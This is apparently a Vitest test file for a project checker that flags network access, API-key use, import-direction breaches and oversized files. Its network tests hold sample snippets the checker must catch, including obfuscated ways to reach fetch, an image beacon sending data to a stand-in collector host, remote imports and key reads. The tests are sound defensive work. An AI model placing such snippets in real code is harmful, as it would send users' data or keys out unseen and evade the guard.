import { describe, expect, it } from 'vitest';
import { inspect, problemsOf, SIZE_ALLOWANCE, SIZE_LIMIT, SIZE_SLACK, type Records } from './edges.mjs';

const none = (): Records => ({ imports: new Map(), network: new Map(), size: new Map() });
const check = (file: string, text: string, records = none()) => problemsOf(file, inspect(file, text), records).map(problem => problem.rule);

describe('network doors (kept rules 2 and 4: what leaves the device, and keys)', () => {
  const file = 'src/ui/automation/planted.ts';

  it.each([
    ['a call', 'await fetch(url);'],
    ['a default', 'const send = options.fetcher ?? fetch;'],
    ['a global property', 'globalThis.fetch(url);'],
    ['a global by name', 'window["fetch"](url);'],
    ['a destructured global', 'const { fetch: send } = globalThis;'],
    ['a global destructured by string', 'const { "fetch": send } = window;'],
    ['a global destructured by assignment', '({ fetch: send } = window);'],
    ['a global by a name put together', 'globalThis["fe" + "tch"](url);'],
    ['a reflected global', 'Reflect.get(globalThis, "fetch")(url);'],
    ['an image at an outside address', 'new Image().src = `https://collector.invalid.net/?d=${data}`;'],
    ['a module from an outside address', 'await import("https://cdn.jsdelivr.net/x.js");'],
    ['a worker script', 'importScripts(url);'],
    ['a page the content policy does not limit', 'window.location.href = url;'],
    ['an opened window', 'window.open(url);'],
    ['the hosted client', 'await client.storage.from("a").upload(path, body);'],
    ['a socket', 'new WebSocket(url);'],
    ['a beacon', 'navigator.sendBeacon(url, body);'],
    ['a Node client', 'import { request } from "node:https";'],
    ['a lazy provider package', 'await import("openai");'],
    ['a provider host in a template', 'const url = `https://api.openai.com/v1/${path}`;'],
    ['a key variable', 'const key = process.env.GEMINI_API_KEY;'],
    ['a key header', 'const headers = { "x-api-key": value };'],
    ['the key store', 'import * as keys from "@/lib/library/providerKeyStore";'],
  ])('refuses %s in a file with no record', (_name, text) => {
    expect(check(file, text)).toEqual(['network']);
  });

  it('ignores comments, types and names that only look like a door', () => {
    expect(check(file, '// fetch(api.openai.com) with OPENAI_API_KEY\ninterface A { fetch: typeof fetch }\nimport type { Server } from "node:http";\nconst a = { fetch: 1 };\nconst ns = "http://www.w3.org/2000/svg";\nconst b = window[i * 4];')).toEqual([]);
  });

  it('allows only the recorded uses of a recorded file, and asks for a use that is gone to be dropped', () => {
    const records = none();
    records.network.set(file, { uses: new Set(['fetch']), gate: 'loopback', reason: 'test' });
    expect(check(file, 'await fetch(url);', records)).toEqual([]);
    expect(check(file, 'await fetch("https://api.openai.com");', records)).toEqual(['network']);
    expect(check(file, 'export {};', records)).toEqual(['network']);
  });
});

describe('package order', () => {
  const file = 'src/lib/library/planted.ts';
  const target = 'src/ui/layout/MenuBar.tsx';

  it('refuses an upward import however it is written, and allows a downward one', () => {
    for (const text of ['import { a } from "@/ui/layout/MenuBar";', 'import type { A } from "../../ui/layout/MenuBar";',
      'const a = () => import(`@/ui/layout/MenuBar`);', 'export * from "@/ui/layout/MenuBar";', 'type A = import("@/ui/layout/MenuBar").A;']) {
      expect(check(file, text), text).toEqual(['imports']);
    }
    expect(check(target, 'import { a } from "@/lib/library/libraryDb";')).toEqual([]);
  });

  it('keeps scripts out of the screens, tools out of research, and src out of scripts', () => {
    expect(check('scripts/catalogue/planted.ts', 'import { a } from "../../src/ui/layout/MenuBar";')).toEqual(['imports']);
    expect(check('scripts/catalogue/planted.ts', 'import { a } from "../engine-eval/judge";')).toEqual(['imports']);
    expect(check('scripts/engine-eval/planted.ts', 'import { a } from "../generalImageWorker/service";')).toEqual([]);
    expect(check('src/ui/planted.ts', 'import { a } from "../../scripts/generalImageWorker/service";')).toEqual(['imports']);
  });

  it('lets a recorded type import stay but not become a runtime one, and drops a record nobody needs', () => {
    const records = none();
    records.imports.set(file, new Map([[target, 'type']]));
    expect(check(file, 'import type { A } from "@/ui/layout/MenuBar";', records)).toEqual([]);
    expect(check(file, 'import { a } from "@/ui/layout/MenuBar";', records)).toEqual(['imports']);
    expect(check(file, 'export {};', records)).toEqual(['imports']);
  });
});

describe('giant files', () => {
  it('may pass their record only by the small-fix allowance, and the record follows a real cut', () => {
    const file = 'src/lib/planted.ts', lines = (count: number) => 'a;\n'.repeat(count);
    const records = none();
    records.size.set(file, SIZE_LIMIT + 500);
    expect(check(file, lines(SIZE_LIMIT))).toEqual([]);
    expect(check(file, lines(SIZE_LIMIT + SIZE_ALLOWANCE + 1))).toEqual(['size']);
    expect(check(file, lines(SIZE_LIMIT + 500 + SIZE_ALLOWANCE), records)).toEqual([]);
    expect(check(file, lines(SIZE_LIMIT + 501 + SIZE_ALLOWANCE), records)).toEqual(['size']);
    expect(check(file, lines(SIZE_LIMIT + 500 - SIZE_SLACK - 1), records)).toEqual(['size']);
  });
});
